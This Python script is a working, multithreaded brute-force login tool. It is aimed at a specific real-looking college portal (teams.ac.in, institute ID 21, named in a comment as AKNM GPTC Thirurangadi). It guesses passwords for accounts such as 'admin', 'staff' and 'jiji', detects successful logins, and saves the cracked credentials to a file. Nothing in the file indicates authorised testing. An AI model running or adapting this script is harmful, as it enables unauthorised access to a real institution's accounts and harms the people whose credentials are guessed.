import requests
import threading
from queue import Queue

# === CONFIG ===
base_url = "https://teams.ac.in"
school_id = "21"  # AKNM GPTC Thirurangadi
username_list = ["jiji", "admin", "staff"]
base_passwords = ["lal", "lal123", "lal@2024", "lal2025"]
failure_text = "Incorrect username or password!"
stop_after_first_hit = True
num_threads = 5

# === Smart password generator ===
def generate_passwords(user):
    patterns = [
        f"{user}",
        f"{user}123",
        f"{user}@123",
        f"{user}@2024",
        f"{user}2024",
        f"{user}!",
        "lal",
        "lal123",
        "lal@2024",
        "lal2025"
    ]
    return list(set(patterns))  # Remove duplicates

# === Queue setup ===
combo_queue = Queue()
found = threading.Event()

for user in username_list:
    for password in generate_passwords(user):
        combo_queue.put((user, password))

# === Brute force worker ===
def brute_worker():
    while not combo_queue.empty() and not found.is_set():
        user, pwd = combo_queue.get()
        try:
            session = requests.Session()

            # Step 1: Select school
            session.post(f"{base_url}/index.php?r=site/select-inst", data={"institute_id": school_id})

            # Step 2: Attempt login
            response = session.post(
                f"{base_url}/index.php?r=site/login",
                data={
                    "LoginForm[username]": user,
                    "LoginForm[password]": pwd
                }
            )

            # Step 3: Analyze response
            if failure_text not in response.text and "dashboard" in response.text.lower():
                print(f"[✅] SUCCESS: {user} / {pwd}")
                with open("hits_pro.txt", "a") as f:
                    f.write(f"{user}:{pwd}\n")
                if stop_after_first_hit:
                    found.set()
            else:
                print(f"[❌] Failed: {user} / {pwd}")
        except Exception as e:
            print(f"[⚠️] Error with {user}:{pwd} -> {e}")
        finally:
            combo_queue.task_done()

# === Start threads ===
threads = []
for _ in range(num_threads):
    t = threading.Thread(target=brute_worker)
    t.start()
    threads.append(t)

for t in threads:
    t.join()

print("\n🔚 Brute force completed.")
